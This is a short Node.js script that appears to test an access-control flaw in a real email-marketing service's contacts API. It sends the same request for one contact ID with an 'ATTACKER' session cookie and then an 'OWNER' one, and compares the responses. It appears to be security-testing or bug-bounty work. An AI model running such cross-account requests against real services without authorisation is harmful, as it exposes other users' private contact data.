const fs=require('fs');
const C1=fs.readFileSync('cookie1.txt','utf8');
const C2=fs.readFileSync('cookie2.txt','utf8');
(async()=>{
 for(const [w,c] of [['ATTACKER',C1],['OWNER',C2]]){
  const r=await fetch('https://app.omnisend.com/REST/contacts/v2/contacts?ids=6b3590ed8b8f103981093020',{headers:{cookie:c,accept:'application/json'}});
  const t=await r.text();
  console.log(w,r.status,t.slice(0,160));
 }
})();
